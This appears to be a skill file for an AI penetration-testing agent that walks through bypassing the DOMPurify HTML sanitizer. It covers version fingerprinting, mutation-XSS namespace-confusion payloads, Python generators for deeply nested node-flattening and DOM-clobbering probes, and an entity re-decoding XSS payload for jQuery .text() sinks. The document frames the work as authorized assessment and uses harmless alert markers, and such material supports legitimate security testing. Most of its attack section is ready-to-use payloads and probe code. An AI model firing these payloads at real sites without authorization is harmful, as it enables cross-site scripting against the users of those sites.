---
name: dompurify-mxss-bypass
description: Crafts mutation XSS payloads, identifies namespace confusion vectors, and exploits parsing differentials in DOMPurify HTML sanitizer. Use when DOMPurify.sanitize() detected in target JS source (CDN include or npm module).
---

# DOMPurify mXSS Bypass

## Execution boundary

Use the agent's provided execution interfaces to implement this method in standard-library code, or use exposed browser, HTTP/DNS, socket, and file operations. Do not discover, install, or invoke host utilities or external security tools, including via subprocesses; do not call provider SDKs or capability-specific helper APIs. Target API requests and source/payload snippets describe the application being assessed. A missing named tool is not a blocker: implement its relevant logic directly. Only if an essential operation cannot be implemented with the available interfaces, identify that operation and explain what remains unverified.

## Pattern
- `DOMPurify.sanitize()` calls in JavaScript source
- CDN includes: `cdn.jsdelivr.net/npm/dompurify` or `cdnjs.cloudflare.com/ajax/libs/dompurify`
- Sanitized HTML inserted via `.innerHTML` or `.outerHTML`
- Historical payloads below target releases around 3.1.1–3.1.2; record the actual version, sanitizer configuration, DOM implementation, and browser.

## Workflow
1. **Fingerprint version** — inspect `DOMPurify.version`, the dependency metadata, CDN URL, or bundled version comment in the supplied application.
2. **Test namespace confusion** — submit the SVG/title probe to an approved test field and compare its raw input, sanitized output, and final DOM.
3. **If stripped, check DOM mutation** — inspect the resulting node tree after each parse. Mutation alone is evidence of a parsing differential, not proof of XSS.
4. **Test node flattening** — examine bounded nesting around the historical 506-node boundary and record which nodes change namespace or parent.
5. **Test DOM clobbering depth reset** — examine the historical nested-form/`parentNode` pattern and track the depth-accounting behavior.
6. **Trace post-sanitization sinks** — follow `.text()` / `.val()` / `.textContent` output into `.innerHTML` / `.html()` / `document.write()` downstream of DOMPurify.
7. **Test entity re-decoding** — if post-sanitization sink found, inject `&lt;img src=x onerror=alert(document.domain)&gt;`
8. **Confirm execution** — capture a harmless execution marker, exact version, configuration, payload, and DOM context. Compare with plain text and a normally stripped event-handler payload; remove stored test content afterward.

## Probe
**Namespace Confusion (<=3.1.2):**
```html
<svg><title><img src=x onerror=alert(1)><caption><caption></caption></caption></title></svg>
```
**Node Flattening Probe** — generate concrete inputs around the historical boundary:
```python
def flattening_probe(depth):
    return "<div>" * depth + "<svg><style>MARKER</style></svg>" + "</div>" * depth

probes = [flattening_probe(depth) for depth in (505, 506, 507)]
```
**DOM Clobbering Depth Reset Probe:**
```python
probe = '<form id="parentNode">' + "<form>" * 508
probe += "</form>" * 508 + "</form><style>MARKER</style>"
```
These are structural probes, not complete execution proofs. An `alert(1)` string inside a style element does not execute JavaScript by itself. Use the observed mutation to construct a surviving executable node in the actual sink; do not report these skeletons as working bypasses.
## Post-Sanitization Bypass: jQuery .text() Entity Re-decoding

Not an mXSS — a post-sanitization data flow bug where downstream code decodes DOMPurify's safe output back into dangerous HTML:

```javascript
// Vulnerable pattern:
const clean = DOMPurify.sanitize(value);        // entities preserved (safe)
const $el = $('<div>' + clean + '</div>');       // browser decodes entities into DOM text
const text = $el.text();                          // .text() reads decoded content as raw string
el.innerHTML = text;                              // re-parses raw string as HTML → XSS
```

**Payload:** `&lt;img src=x onerror=alert(document.domain)&gt;`

Same applies to `.val()` and `.textContent` reads that feed into innerHTML.

**Detection:** Trace `.text()` or `.val()` output into `.innerHTML` or `.html()` — especially when DOMPurify sits upstream.

## Indicators
- Payload executes despite DOMPurify presence in source code
- Works only after DOM insertion (string looks safe, DOM isn't)
- Deep nesting or namespace tags succeed when simple XSS payloads fail
- Entity-encoded payloads execute when raw payloads are stripped (jQuery .text() chain)

## Chain With
- unicode-normalization-bypass (Unicode payload variants through sanitizer)
- dom-vulnerability-static-analysis (trace .text()/.val() → innerHTML patterns)

## Reference
https://mizu.re/post/exploring-the-dompurify-library-bypasses-and-fixes
